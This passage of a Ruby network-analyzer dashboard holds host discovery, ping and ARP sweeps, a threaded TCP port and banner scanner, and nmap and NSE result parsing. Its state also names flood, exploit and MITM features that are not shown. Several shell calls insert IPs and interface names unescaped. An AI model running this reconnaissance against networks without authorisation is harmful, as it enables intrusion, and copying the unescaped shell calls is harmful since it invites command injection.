                  title: 'TLS yapılandırması doğrulandı (bulgu yok)',
                  severity: 'info', evidence: { protocol: result[:protocol], cipher: result[:cipher] },
                  verification: 'attack_base_tls_configuration_audit')]
    end

    # STATE - Global durum yönetimi
    CLIENTS = []
    CLIENTS_MUTEX = Mutex.new
    STATE = {
      hosts: {}, conversations: [], alerts: [], packets_total: 0,
      bandwidth: { history: [] }, proto_stats: {}, threat_score: 0,
      started_at: Time.now.to_s, interface: nil, gateway: nil,
      subnet: nil, discovered_ips: [], current_network: nil,
      captured_packets: [], remote_sessions: {}, device_usage: {},
      flood_tests: {}, exploit_tests: {}, scan_sessions: {},
      capturing: false, capture_pid: nil, capture_thread: nil,
      capture_backend: nil, capture_error: nil, capture_interface: nil,
      capture_filter: nil, capture_started: nil,
      threat_ips: [], threat_results: {}, uptime_start: Time.now.to_s,
      vulnerabilities: [], payloads: [], auxiliary_results: {},
      nmap_results: {}, network_events: [], active_scans: {}, portscan_results: {}, stress_results: {},
      vuln_results: {}, deep_results: {}, tool_results: {}, tool_install_tasks: {}, cve_results: {}, honeypot_results: {}, dr_results: {},
      impact_results: {}, malware_tasks: {}, nessus_tasks: {}, nessus_imports: {}, shannon_tasks: {}, asset_tasks: {},
      compliance_tasks: {}, network_current_cache: nil, baseline_diff: nil, evidence: {},
      mfa_results: [], destroy_results: {}, proxy_runtime: nil,
      load_harness_runs: {}, mitm_audits: [],
      evaluation: { completed: false, sources: {}, last_scan_at: nil },
      score_context: nil,
      vuln_verifications: [], cape_tasks: {}, malware_reputations: []
    }
    STATE_MUTEX = Mutex.new
    MAX_SCAN_THREADS = 50
    # Çalışan flood işlerinin iplik kaydı (acil durdurma gerçek iplik sayısını
    # raporlayabilsin ve bekleme/force-kill sınırlı olsun diye).
    FLOOD_JOBS = {}
    FLOOD_JOBS_MUTEX = Mutex.new
    FLOOD_EMERGENCY_WAIT_SEC = 1.5
    FLOOD_EMERGENCY_FORCE_WAIT_SEC = 0.3

    # ==========================================
    # NETWORK DISCOVERY - GELİŞTİRİLMİŞ
    # ==========================================
    
    # Sistemde gerçekten var olan ağ arayüzlerini platforma göre listele
    def self.list_interfaces
      active = STATE_MUTEX.synchronize { STATE[:current_network]&.[](:interface) }
      rows = []

      case NetworkAnalyzer::Portable.platform
      when :windows
        ps_script = <<~PS
          Get-NetAdapter | ForEach-Object {
            $a = $_
            $ips = @(Get-NetIPAddress -InterfaceIndex $a.ifIndex -AddressFamily IPv4 -ErrorAction SilentlyContinue | Select-Object -ExpandProperty IPAddress)
            $gw = @(Get-NetRoute -InterfaceIndex $a.ifIndex -DestinationPrefix '0.0.0.0/0' -ErrorAction SilentlyContinue | Select-Object -First 1 -ExpandProperty NextHop)
            $gateway = ''
            if ($gw.Count -gt 0) { $gateway = $gw[0] }
            [pscustomobject]@{
              name = $a.Name
              description = $a.InterfaceDescription
              status = $a.Status.ToString()
              mac = $a.MacAddress
              speed = $a.LinkSpeed
              ips = $ips
              gateway = $gateway
            }
          } | ConvertTo-Json -Compress -Depth 4
        PS
        script_path = File.join(Dir.tmpdir, "netanalyzer_ifaces_#{Process.pid}.ps1")
        parsed = []
        begin
          File.write(script_path, ps_script)
          cmd = "powershell -NoProfile -ExecutionPolicy Bypass -File \"#{script_path.tr('\\', '/')}\" 2>nul"
          parsed = JSON.parse(`#{cmd}`.to_s) rescue []
        ensure
          File.delete(script_path) rescue nil
        end
        parsed = [parsed] if parsed.is_a?(Hash)
        rows = Array(parsed).reject { |a| a['status'].to_s.downcase.include?('not present') }.map do |a|
          ips = Array(a['ips']).map(&:to_s).reject(&:empty?)
          {
            name: a['name'].to_s,
            description: a['description'].to_s,
            status: a['status'].to_s,
            mac: a['mac'].to_s,
            speed: a['speed'].to_s,
            ips: ips,
            gateway: a['gateway'].to_s,
            default_route: !a['gateway'].to_s.empty?
          }
        end
      when :macos
        route_out = `route -n get default 2>/dev/null`.to_s
        default_if = route_out[/interface:\s*(\S+)/, 1]
        default_gw = route_out[/gateway:\s*([\d.]+)/, 1]
        current = nil
        `ifconfig -a 2>/dev/null`.to_s.each_line do |line|
          if line =~ /^(\S+):\s/
            current = { name: $1, description: $1, status: 'down', mac: nil, speed: '', ips: [], gateway: '', default_route: false }
            rows << current
          elsif current
            current[:ips] << $1 if line =~ /inet\s+([\d.]+)/
            current[:mac] = $1 if line =~ /ether\s+([0-9a-f:]+)/i
            current[:status] = $1 if line =~ /status:\s*(\S+)/
          end
        end
        rows.each do |r|
          r[:default_route] = (r[:name] == default_if)
          r[:gateway] = default_gw.to_s if r[:default_route]
        end
      else # linux / bsd
        default_if = `ip route 2>/dev/null | awk '$1=="default" {print $5; exit}'`.to_s.strip
        default_gw = `ip route 2>/dev/null | awk '$1=="default" {print $3; exit}'`.to_s.strip
        `ip -o link show 2>/dev/null`.to_s.each_line do |line|
          next unless line =~ /^\d+:\s+([^:@]+)/
          rows << {
            name: $1.strip,
            description: $1.strip,
            status: line.include?('state UP') ? 'up' : 'down',
            mac: line[/link\/ether\s+([0-9a-f:]+)/i, 1],
            speed: '',
            ips: [],
            gateway: '',
            default_route: false
          }
        end
        `ip -o addr show 2>/dev/null`.to_s.each_line do |line|
          next unless line =~ /^\d+:\s+([^:@]+)/
          name = $1.strip
          row = rows.find { |r| r[:name] == name }
          if row && line =~ /\binet\s+([\d.]+)\/(\d+)/
            row[:ips] << $1
          end
        end

        # `ip` yoksa / eski distro ise ifconfig -a fallback
        if rows.empty?
          current = nil
          `ifconfig -a 2>/dev/null`.to_s.each_line do |line|
            if line =~ /^(\S+?):?\s+(?:flags=|Link encap)/
              current = { name: $1, description: $1, status: line.include?('UP') ? 'up' : 'down', mac: nil, speed: '', ips: [], gateway: '', default_route: false }
              rows << current
            elsif current
              current[:ips] << $1 if line =~ /inet\s+(?:addr:)?([\d.]+)/
              current[:mac] = $1 if line =~ /(?:HWaddr|ether)\s+([0-9a-f:]{17})/i
            end
          end
        end

        if default_if.empty?
          `route -n 2>/dev/null`.to_s.each_line do |line|
            f = line.split
            next unless f[0] == '0.0.0.0' && f.length >= 8
            default_gw = f[1]
            default_if = f[7]
            break
          end
        end

        rows.each do |r|
          r[:default_route] = (r[:name] == default_if)
          r[:gateway] = default_gw.to_s if r[:default_route]
        end
      end

      rows.each { |r| r[:is_active] = (r[:name] == active.to_s) }
      rows.sort_by { |r| [r[:is_active] ? 0 : 1, r[:default_route] ? 0 : 1, r[:name].to_s] }
    rescue => e
      puts "Interface list error: #{e.message}"
      []
    end

    def self.discover_current_network
      begin
        ip   = nil
        cidr = 24
        iface = nil

        case NetworkAnalyzer::Portable.platform
        when :windows
          # Windows: PowerShell ile aktif (gateway'li) arayüzü bul
          ps_iface = `powershell -NoProfile -Command "(Get-NetRoute -DestinationPrefix '0.0.0.0/0' | Sort-Object RouteMetric | Select-Object -First 1).InterfaceAlias" 2>nul`.strip
          iface = ps_iface.empty? ? 'Wi-Fi' : ps_iface

          ip_out = `powershell -NoProfile -Command "Get-NetIPAddress -InterfaceAlias '#{iface}' -AddressFamily IPv4 | Select-Object -ExpandProperty IPAddress" 2>nul`.strip
          ip = ip_out.empty? ? nil : ip_out.split("\n").first.strip

          mask_out = `powershell -NoProfile -Command "Get-NetIPAddress -InterfaceAlias '#{iface}' -AddressFamily IPv4 | Select-Object -ExpandProperty PrefixLength" 2>nul`.strip
          cidr = mask_out.empty? ? 24 : mask_out.split("\n").first.strip.to_i

          gw_out = `powershell -NoProfile -Command "(Get-NetRoute -DestinationPrefix '0.0.0.0/0' -InterfaceAlias '#{iface}' | Select-Object -First 1).NextHop" 2>nul`.strip
          gateway = gw_out.empty? ? nil : gw_out.split("\n").first.strip

        when :macos
          iface_out = `route -n get default 2>/dev/null`
          iface     = iface_out.match(/interface:\s*(\S+)/)&.[](1) || 'en0'
          ifconfig_out = `ifconfig #{iface} 2>/dev/null`
          # inet addr + hex mask
          ip_match  = ifconfig_out.match(/inet\s+([\d.]+)\s+netmask\s+(0x[0-9a-fA-F]+)/)
          if ip_match
            ip       = ip_match[1]
            mask_hex = ip_match[2]
            mask_int = mask_hex.to_i(16)
            cidr     = (0..31).count { |i| (mask_int >> i) & 1 == 1 }
          end
          gw_match = iface_out.match(/gateway:\s*([\d.]+)/)
          gateway  = gw_match ? gw_match[1] : nil

        else # :linux
          iface_match = `ip route get 8.8.8.8 2>/dev/null`.match(/dev\s+(\S+)/)
          iface       = iface_match ? iface_match[1] : 'eth0'
          ip_info     = `ip addr show #{iface} 2>/dev/null`.match(/inet\s+([\d.]+)\/(\d+)/)
          if ip_info
            ip   = ip_info[1]
            cidr = ip_info[2].to_i
          else
            # ifconfig fallback (eski distro)
            ifc_out = `ifconfig #{iface} 2>/dev/null`
            ip_match = ifc_out.match(/inet\s+(?:addr:)?([\d.]+)/)
            ip       = ip_match ? ip_match[1] : nil
          end
          gateway = `ip route 2>/dev/null | grep default | awk '{print $3}' | head -1`.strip
        end

        return nil unless ip && !ip.empty?

        subnet_mask = IPAddr.new('255.255.255.0').mask(cidr).to_s rescue '255.255.255.0'
        network     = ip.sub(/\.\d+$/, '.0')

        network_info = {
          interface: iface,
          ip:        ip,
          subnet:    subnet_mask,
          cidr:      cidr,
          network:   network,
          broadcast: ip.sub(/\.\d+$/, '.255'),
          gateway:   gateway.to_s.strip,
          platform:  NetworkAnalyzer::Portable.platform.to_s,
          range:     (1..254).map { |i| "#{network.sub(/\.0$/, '')}.#{i}" }
        }

        add_network_event('network_discovered', "Network discovered: #{ip}/#{cidr}", { network: network_info })
        network_info
      rescue => e
        puts "Network discovery error: #{e.message}"
        add_network_event('error', "Network discovery failed: #{e.message}")
        nil
      end
    end

    def self.ping_host(ip, timeout = 1)
      system(NetworkAnalyzer::Portable.ping_cmd(ip, timeout))
    rescue
      false
    end

    # Ping çıktısından gecikme ve paket kaybı (platform/locale bağımsız)
    def self.ping_stats(ip, count = 2)
      cmd = if NetworkAnalyzer::Portable.windows?
              "ping -n #{count} -w 1000 #{ip}"
            else
              "ping -c #{count} -W 1 #{ip}"
            end
      out = `#{cmd} 2>&1`.to_s
      latency = out[/(?:time|zaman)[=<]\s*([\d.]+)\s*ms/i, 1]&.to_f
      loss    = out[/([\d.]+)%\s*(?:packet\s*)?(?:loss|kayıp)/i, 1]&.to_f
      loss    = 100.0 if loss.nil? && out !~ /(?:Received|Alınan)\s*=\s*[1-9]|bytes\s+from/i
      { latency_ms: latency, loss_pct: loss }
    rescue
      { latency_ms: nil, loss_pct: nil }
    end

    def self.resolve_hostname(ip)
      Timeout.timeout(1.5) { Resolv.getname(ip) }
    rescue
      nil
    end

    # NetBIOS adı (Windows cihazları için)
    def self.netbios_name(ip)
      return nil unless NetworkAnalyzer::Portable.windows?
      out = Timeout.timeout(2) { `nbtstat -A #{ip} 2>NUL`.to_s }
      out[/^\s*([A-Za-z0-9_-]{1,15})\s+<00>/, 1]&.strip
    rescue
      nil
    end

    def self.multicast_mac?(mac)
      first = mac.to_s.split(':').first.to_i(16)
      (first & 0x01) == 1
    rescue
      false
    end

    def self.locally_administered_mac?(mac)
      first = mac.to_s.split(':').first.to_i(16)
      (first & 0x02) != 0
    rescue
      false
    end

    def self.vendor_for_mac(mac)
      return 'Unknown' if mac.nil? || mac.to_s.empty?
      return 'Randomized / Private MAC' if locally_administered_mac?(mac)
      v = NetworkAnalyzer::OUILookup.lookup(mac) rescue nil
      v.is_a?(String) && !v.empty? ? v : 'Unknown'
    end

    def self.device_label(ip, device)
      net = STATE_MUTEX.synchronize { STATE[:current_network] }
      return 'This machine' if net && net[:ip] == ip
      return 'Gateway / Router' if net && net[:gateway] == ip
      vendor = device[:vendor].to_s
      return 'Mobile / randomized MAC' if vendor.include?('Randomized')
      return "#{vendor} device" unless vendor.empty? || vendor == 'Unknown'
      device[:type].to_s.include?('arp') ? 'LAN device (ARP)' : 'Network device'
    end

    # Cihaz kaydını MAC/vendor/hostname/sahip bilgileriyle zenginleştir
    def self.enrich_device(dev)
      d = dev.dup
      d[:mac]     = d[:mac].to_s.empty? ? nil : d[:mac]
      d[:vendor]  = vendor_for_mac(d[:mac])
      d[:hostname] ||= (resolve_hostname(d[:ip]) || netbios_name(d[:ip]))
      d[:hostname] = nil if d[:hostname].to_s.empty?
      d[:device_type] = device_label(d[:ip], d)
      d[:owner] = d[:hostname] || (d[:vendor] == 'Unknown' ? 'Unknown owner' : d[:vendor])
      d
    end

    def self.arp_entries_for(network_info)
      network_info ||= {}
      arp_output  = `#{NetworkAnalyzer::Portable.arp_cmd}`.to_s
      entries = NetworkAnalyzer::Portable.parse_arp(arp_output) || []
      prefix = network_info[:ip].to_s.sub(/\.\d+$/, '')
      kept = entries.reject do |ip, mac|
        ip.nil? || ip.empty? ||
          ip == network_info[:ip] ||
          !ip.start_with?(prefix + '.') ||
          multicast_mac?(mac) ||
          mac.to_s.downcase == 'ff:ff:ff:ff:ff:ff'
      end
      kept.to_h
    rescue StandardError
      {}
    end

    def self.scan_network_devices(network_info)
      return [] unless network_info

      base_prefix = network_info[:ip].sub(/\.\d+$/, '.')
      active_ips  = []
      ips_mutex   = Mutex.new

      # 1) Ping taraması (max 50 eşzamanlı thread)
      semaphore = Mutex.new
      active_count = 0
      cond = ConditionVariable.new
      all_threads = []

      (1..254).each do |i|
        target = "#{base_prefix}#{i}"
        next if target == network_info[:ip]

        semaphore.synchronize do
          while active_count >= MAX_SCAN_THREADS
            cond.wait(semaphore)
          end
          active_count += 1
        end

        t = Thread.new(target) do |ip|
          begin
            if self.ping_host(ip)
              ips_mutex.synchronize { active_ips << ip }
            end
          ensure
            semaphore.synchronize do
              active_count -= 1
              cond.signal
            end
          end
        end
        all_threads << t
      end
      all_threads.each(&:join)

      # 2) ARP tablosunu ping'lerden SONRA oku (MAC bilgisi burada gelir)
      arp_map = arp_entries_for(network_info).to_h

      # 3) ARP + ping sonuçlarını birleştir
      devices = (arp_map.keys | active_ips).map do |ip|
        raw = {
          ip:        ip,
          mac:       arp_map[ip],
          type:      arp_map[ip] ? 'arp_discovered' : 'ping_discovered',
          status:    'active',
          last_seen: Time.now.to_s,
          hostname:  nil
        }
        enrich_device(raw)
      end

      devices = devices.select { |d| d[:ip] && !d[:ip].empty? }
                       .uniq { |d| d[:ip] }
                       .sort_by { |d| d[:ip].split('.').map(&:to_i) }

      add_network_event('devices_discovered', "Found #{devices.length} devices", { count: devices.length })
      devices
    end

    def self.add_network_event(event_type, message, data = {})
      STATE_MUTEX.synchronize do
        STATE[:network_events] ||= []
        STATE[:network_events] << {
          type: event_type,
          message: message,
          data: data,
          timestamp: Time.now.to_s,
          timestamp_f: Time.now.to_f
        }
        STATE[:network_events] = STATE[:network_events].last(100) # Son 100 event
      end
      broadcast('network_event', { type: event_type, message: message, data: data })
    end

    # ==========================================
    # NMAP / ZENMAP TARZI TARAMA
    # ==========================================

    def self.tcp_open?(host, port, timeout = 0.4)
      Socket.tcp(host, port, connect_timeout: timeout) { |s| s.close }
      true
    rescue
      false
    end

    def self.arp_mac_for(host)
      entries = NetworkAnalyzer::Portable.parse_arp(`#{NetworkAnalyzer::Portable.arp_cmd}`.to_s)
      entries[host.to_s]
    rescue
      nil
    end

    def self.host_discovery(target)
      started = Time.now
      mac = arp_mac_for(target)
      alive = tcp_open?(target, 80) || tcp_open?(target, 443) ||
              tcp_open?(target, 135) || system(NetworkAnalyzer::Portable.ping_cmd(target, 1))
      info = {
        target: target,
        alive: !!alive,
        latency_ms: ((Time.now - started) * 1000).round(1),
        hostname: resolve_hostname(target),
        netbios: netbios_name(target),
        mac: mac,
        vendor: vendor_for_mac(mac),
        os: detect_os(target)
      }
      info[:device_type] = device_label(target, info)
      info
    rescue
      { target: target, alive: false, latency_ms: nil, hostname: nil, mac: nil, vendor: 'Unknown', os: { name: 'Unknown', confidence: '0%' } }
    end

    def self.discover_hosts_in(target)
      return [target] unless target.to_s.include?('/')
      range = IPAddr.new(target).to_range
      return [range.first.to_s] if range.count > 512
      ips = range.map(&:to_s)
      found = []
      mutex = Mutex.new
      ips.each_slice(30) do |batch|
        threads = batch.map do |ip|
          Thread.new do
            if system(NetworkAnalyzer::Portable.ping_cmd(ip, 1))
              mutex.synchronize { found << ip }
            end
          end
        end
        threads.each(&:join)
      end
      found.sort_by { |ip| ip.split('.').map(&:to_i) }
    rescue
      [target]
    end

    def self.traceroute(target, max_hops = 10)
      out = Timeout.timeout(30) { `#{NetworkAnalyzer::Portable.traceroute_cmd(target, max_hops)}`.to_s }
      NetworkAnalyzer::Portable.parse_traceroute(out)
    rescue
      []
    end

    def self.finalize_nmap_cancel(scan_id, results, target)
      results[:status] = 'cancelled'
      results[:end_time] = Time.now.to_s
      results[:duration] = Time.now - Time.parse(results[:start_time])
      STATE_MUTEX.synchronize do
        STATE[:nmap_results][scan_id] = results
        STATE[:active_scans].delete(scan_id)
      end
      add_network_event('nmap_cancelled', "Nmap scan cancelled: #{target}", { scan_id: scan_id })
      broadcast('nmap_cancelled', { scan_id: scan_id, results: results })
    end

    # Yerleşik TCP connect + banner motoru. Ana Nmap arayüzü artık gerçek nmap
    # binary'sini kullanır; bu metod yalnızca manuel/dahili karşılaştırma içindir.
    def self.tcp_connect_scan(target, options = {})
      results = {
        target: target,
        scan_type: options[:scan_type] || 'tcp_connect',
        method: 'tcp_connect_banner',
        ports: options[:ports] || '1-1000',
        start_time: Time.now.to_s,
        status: 'running',
        open_ports: [],
        services: [],
        host_discovery: {},
        hosts: [],
        os_guess: nil,
        traceroute: [],
        scripts: {},
        vulnerabilities: [],
        security_audit: [],
        audit_summary: nil
      }
      
      scan_id = SecureRandom.hex(8)
      
      Thread.new do
        begin
          STATE_MUTEX.synchronize do
            STATE[:nmap_results][scan_id] = results
            STATE[:active_scans][scan_id] = { status: 'running', target: target }
          end
          
          broadcast('nmap_started', { scan_id: scan_id, target: target })

          emit_stage = lambda do |stage, pct, detail|
            next if scan_cancelled?(scan_id)
            broadcast('nmap_progress', {
              scan_id: scan_id, stage: stage, progress: pct, detail: detail
            })
          end

          # 1) Ağ ve ana makine keşfi
          emit_stage.call('discovery', 2, 'Ağ ve ana makine keşfi başlıyor')
          if target.to_s.include?('/')
            results[:hosts] = NetworkAnalyzer::DashboardServer.discover_hosts_in(target)
            scan_host = results[:hosts].first || target
          else
            results[:hosts] = [target]
            scan_host = target
          end
          results[:host_discovery] = NetworkAnalyzer::DashboardServer.host_discovery(scan_host)
          results[:os_guess] = results[:host_discovery][:os] if options[:os_detect] != false
          emit_stage.call('discovery', 8, "Keşif tamamlandı: #{results[:hosts].length} host, #{results[:host_discovery][:alive] ? 'canlı' : 'erişilemez'}")

          # Port taraması
          ports_to_scan = parse_port_range(results[:ports])
          # ports_to_scan ready
          total_ports = ports_to_scan.length
          scanned = 0
          
          # Paralel tarama (10 thread) - hız için
          timeout_sec = (options[:timeout] || 0.5).to_f
          concurrency = 20
          ports_to_scan.each_slice(concurrency) do |batch|
            break if NetworkAnalyzer::DashboardServer.scan_cancelled?(scan_id)

            threads = batch.map do |port|
              Thread.new do
                next if NetworkAnalyzer::DashboardServer.scan_cancelled?(scan_id)
                begin
                  Timeout.timeout(timeout_sec + 1) do
                    sock = Socket.tcp(scan_host, port, connect_timeout: timeout_sec)
                    sock.close

                    service = guess_service(port)

                    # Port'u hemen ekle (banner beklemeden)
                    entry = {
                      port:    port,
                      state:   'open',
                      service: service,
                      banner:  '',
                      version: nil
                    }
                    results[:open_ports] << entry

                    unless NetworkAnalyzer::DashboardServer.scan_cancelled?(scan_id)
                      broadcast('nmap_port_found', {
                        scan_id: scan_id,
                        port: port,
                        service: service
                      })
                    end

                    # Banner'ı ayrı timeout ile al
                    begin
                      Timeout.timeout(0.3) do
                        b = grab_banner(scan_host, port)
                        entry[:banner] = b
                        entry[:version] = guess_version(b)
                      end
                    rescue
                      # banner alınamadı, sorun değil
                    end
                  end
                rescue Timeout::Error
                  results[:open_ports] << { port: port, state: 'filtered' } if options[:show_filtered]
                rescue Errno::ECONNREFUSED
                  results[:open_ports] << { port: port, state: 'closed' } if options[:show_closed]
                rescue
                  # Port filtered or error
                end

                # Per-port progress
                new_scanned = nil
                STATE_MUTEX.synchronize do
                  st = STATE[:active_scans][scan_id]
                  if st
                    st[:scanned] = (st[:scanned] || 0) + 1
                    new_scanned = st[:scanned]
                  end
                end
                if new_scanned && !NetworkAnalyzer::DashboardServer.scan_cancelled?(scan_id)
                  progress = (new_scanned.to_f / total_ports * 100).round
                  broadcast('nmap_progress', { scan_id: scan_id, stage: 'ports', progress: progress, scanned: new_scanned, total: total_ports, current_port: port, detail: "Port #{port} tarandı" })
                end
              end
            end
            threads.each(&:join)

            # Batch seviyesinde ayrıca progress gönderilmiyor:
            # her port kendi nmap_progress mesajını gönderiyor (bkz. üstteki satır).
            # Aksi halde ara port mesajları overwrite ediliyordu.
          end

          if NetworkAnalyzer::DashboardServer.scan_cancelled?(scan_id)
            NetworkAnalyzer::DashboardServer.finalize_nmap_cancel(scan_id, results, target)
            next
          end

          # 2) OS tespiti (keşifte yapılmadıysa)
          if options[:os_detect] != false && !results[:os_guess]
            emit_stage.call('os', 90, 'İşletim sistemi tespiti yapılıyor')
            results[:os_guess] = NetworkAnalyzer::DashboardServer.detect_os(scan_host)
          end

          # 3) Servis/version bilgisi port taramasında toplandı
          results[:services] = results[:open_ports].select { |p| p[:state] == 'open' }.map do |p|
            {
              port: p[:port],
              service: p[:service],
              state: p[:state],
              banner: p[:banner],
              version: p[:version]
            }
          end

          # 4) NSE benzeri script taraması
          if options[:script_scan]
            emit_stage.call('scripts', 92, 'Script taraması yapılıyor')
            results[:scripts] = NetworkAnalyzer::DashboardServer.run_nmap_scripts(scan_host, results[:open_ports])
          end

          if NetworkAnalyzer::DashboardServer.scan_cancelled?(scan_id)
            NetworkAnalyzer::DashboardServer.finalize_nmap_cancel(scan_id, results, target)
            next
          end

          # 5) Güvenlik denetimi / zafiyet tespiti
          if options[:security_audit] != false
            emit_stage.call('audit', 94, 'Güvenlik denetimi ve zafiyet imzaları uygulanıyor')
            fingerprints = results[:services].map do |s|
              { port: s[:port], service: s[:service], banner: s[:banner], version: s[:version], target: scan_host }
            end
            results[:vulnerabilities] = NetworkAnalyzer::VulnScanner.check_vulnerabilities(fingerprints)
            results[:security_audit] = results[:vulnerabilities].map do |v|
              "#{v[:port]}/tcp #{v[:title]} [#{v[:severity]}] #{v[:cve] || ''}".strip
            end
            scores = { 'critical' => 40, 'high' => 22, 'medium' => 10, 'low' => 4, 'info' => 1 }
            penalty = results[:vulnerabilities].sum { |v| scores.fetch(v[:severity].to_s, 1) }
            results[:audit_summary] = {
              total: results[:vulnerabilities].length,
              score: [100 - penalty, 0].max
            }
            broadcast('nmap_audit', {
              scan_id: scan_id,
              vulnerabilities: results[:vulnerabilities],
              summary: results[:audit_summary]
            })
          end

          # 6) Traceroute
          if options[:traceroute]
            emit_stage.call('traceroute', 97, 'Traceroute yapılıyor')
            results[:traceroute] = NetworkAnalyzer::DashboardServer.traceroute(scan_host)
          end

          if NetworkAnalyzer::DashboardServer.scan_cancelled?(scan_id)
            NetworkAnalyzer::DashboardServer.finalize_nmap_cancel(scan_id, results, target)
            next
          end

          results[:status] = 'completed'
          results[:end_time] = Time.now.to_s
          results[:duration] = Time.now - Time.parse(results[:start_time])

          STATE_MUTEX.synchronize do
            STATE[:nmap_results][scan_id] = results
            STATE[:active_scans].delete(scan_id)
          end
          NetworkAnalyzer::DashboardServer.mark_evaluation_completed!(:nmap)
          record_nmap_vuln_evidence(results)

          add_network_event('nmap_complete', "Nmap scan completed: #{target} - #{results[:open_ports].select{|p| p[:state] == 'open'}.length} open ports, #{results[:vulnerabilities].length} findings", { scan_id: scan_id })
          broadcast('nmap_complete', { scan_id: scan_id, results: results })
          
        rescue => e
          results[:status] = 'error'
          results[:error] = e.message
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(scan_id) }
          broadcast('nmap_error', { scan_id: scan_id, error: e.message })
        end
      end
      
      scan_id
    end

    # Nmap ana arayüzü: gerçek nmap binary'si. Kurulu değilse fail-closed;
    # TCP connect/banner ile sahte "nmap" sonucu üretilmez.
    def self.nmap_scan(target, options = {})
      scan_id = SecureRandom.hex(8)
      results = {
        target: target,
        scan_type: options[:scan_type] || 'syn',
        method: 'real_nmap_binary',
        ports: options[:ports] || '1-1000',
        start_time: Time.now.to_s,
        status: 'running',
        open_ports: [], services: [], host_discovery: {}, hosts: [], nmap_hosts: [],
        os_guess: nil, os_matches: [], traceroute: [], scripts: {},
        vulnerabilities: [], security_audit: [], audit_summary: nil,
        simulated: false, command: nil, scan_flags: nil, raw_excerpt: nil,
        summary: nil, verification: nil
      }

      Thread.new do
        begin
          STATE_MUTEX.synchronize do
            STATE[:nmap_results][scan_id] = results
            STATE[:active_scans][scan_id] = { status: 'running', target: target, tool: 'nmap' }
          end
          broadcast('nmap_started', { scan_id: scan_id, target: target })

          emit_stage = lambda do |stage, pct, detail|
            next if scan_cancelled?(scan_id)
            broadcast('nmap_progress', { scan_id: scan_id, stage: stage, progress: pct, detail: detail })
          end

          flags = build_nmap_flags(options)
          results[:scan_flags] = flags
          emit_stage.call('binary', 3, 'Gerçek nmap binary kontrolü')
          tool_status = NetworkAnalyzer::ToolIntegration.status['nmap'] || {}
          unless tool_status['available'] || tool_status[:available]
            finalize_nmap_error(scan_id, results, target, 'nmap_binary_unavailable',
                                tool_status.merge(scan_flags: flags,
                                                  message: nmap_unavailable_message))
            next
          end

          emit_stage.call('launch', 5, "Gerçek nmap başlatılıyor: #{flags}")
          timeout = [[options[:timeout].to_i, 30].max, 600].min
          tool = NetworkAnalyzer::ToolIntegration.nmap(
            target, flags: flags, timeout: timeout,
            cancelled: -> { scan_cancelled?(scan_id) }
          )

          if tool[:cancelled] || tool[:status] == 'cancelled'
            finalize_nmap_cancel(scan_id, results, target)
            next
          end
          unless tool[:available]
            finalize_nmap_error(scan_id, results, target, tool[:reason] || tool[:error] || 'nmap_scan_failed', tool)
            next
          end

          emit_stage.call('parse', 92, 'Nmap XML çıktısı ayrıştırılıyor')
          results[:command] = tool[:command]
          results[:raw_excerpt] = tool[:raw_excerpt]
          results[:summary] = tool[:summary]
          results[:verification] = tool[:verification]
          results[:stderr_excerpt] = tool[:stderr_excerpt]

          hosts = Array(tool[:hosts])
          results[:nmap_hosts] = hosts
          results[:hosts] = hosts.map { |h| nmap_primary_address(h) }.reject(&:empty?).uniq
          primary = hosts.first || {}
          mac = Array(primary[:addresses]).find { |a| a[:type].to_s == 'mac' } || {}
          results[:host_discovery] = {
            target: target,
            alive: hosts.any? { |h| h[:status].to_s == 'up' } || !hosts.empty?,
            hostname: Array(primary[:hostnames]).first&.[](:name).to_s,
            mac: mac[:address].to_s, vendor: mac[:vendor].to_s,
            os: Array(primary[:os_matches]).first,
            source: 'nmap_xml'
          }

          results[:open_ports] = hosts.flat_map do |h|
            addr = nmap_primary_address(h)
            Array(h[:ports]).map do |p|
              version_parts = [p[:product], p[:version], p[:extrainfo]].map { |x| x.to_s.strip }.reject(&:empty?)
              {
                port: p[:port].to_i, protocol: p[:protocol].to_s,
                state: p[:state].to_s, reason: p[:reason].to_s,
                service: p[:service].to_s, banner: version_parts.join(' '),
                version: p[:version].to_s, method: p[:method].to_s,
                conf: p[:conf].to_s, cpe: Array(p[:cpe]),
                scripts: Array(p[:scripts]), host: addr
              }
            end
          end
          results[:services] = results[:open_ports].select { |p| p[:state] == 'open' }.map do |p|
            { port: p[:port], service: p[:service], state: p[:state],
              banner: p[:banner], version: p[:version], protocol: p[:protocol] }
          end

          results[:os_matches] = Array(primary[:os_matches])
          os = results[:os_matches].first
          results[:os_guess] = if os && !os[:name].to_s.empty?
                                 { name: os[:name], accuracy: os[:accuracy], method: 'nmap -O' }
                               end

          results[:scripts] = {}
          hosts.each do |h|
            Array(h[:ports]).each do |p|
              scripts = Array(p[:scripts])
              results[:scripts][p[:port]] = scripts unless scripts.empty?
            end
          end
          host_scripts = Array(primary[:host_scripts])
          results[:scripts]['host'] = host_scripts unless host_scripts.empty?

          results[:traceroute] = Array(primary[:trace]).map do |hop|
            { hop: hop[:ttl], ip: hop[:ip], host: hop[:host], rtt: hop[:rtt] }
          end

          nse_findings = []
          results[:scripts].each do |port, scripts|
            Array(scripts).each do |script|
              id = script[:id].to_s
              next unless id =~ /vuln|cve/i
              output = script[:output].to_s
              nse_findings << {
                port: port.to_s == 'host' ? nil : port.to_i,
                title: "NSE #{id}",
                severity: 'info',
                description: 'Nmap NSE çıktısı; önem derecesi otomatik çıkarılmadı.',
                evidence: output[0, 1000],
                cve: output[/CVE-\d{4}-\d{4,}/],
                remediation: ''
              }
            end
          end
          results[:vulnerabilities] = nse_findings
          results[:security_audit] = nse_findings.map do |v|
            "#{v[:port] || 'host'} #{v[:title]} #{v[:cve] || ''}".strip
          end
          results[:audit_summary] = {
            total: nse_findings.length, score: nil,
            source: 'nmap --script=vuln', note: 'NSE kanıtları gösterilir; skor üretilmez.'
          }

          broadcast('nmap_audit', {
            scan_id: scan_id, vulnerabilities: results[:vulnerabilities],
            summary: results[:audit_summary]
          })
          results[:open_ports].select { |p| p[:state] == 'open' }.each do |p|
            broadcast('nmap_port_found', { scan_id: scan_id, port: p[:port], service: p[:service] })
          end

          results[:status] = 'completed'
          results[:end_time] = Time.now.to_s
          results[:duration] = Time.now - Time.parse(results[:start_time])
          STATE_MUTEX.synchronize do
            STATE[:nmap_results][scan_id] = results
            STATE[:active_scans].delete(scan_id)
          end
          NetworkAnalyzer::DashboardServer.mark_evaluation_completed!(:nmap)
          record_nmap_vuln_evidence(results)
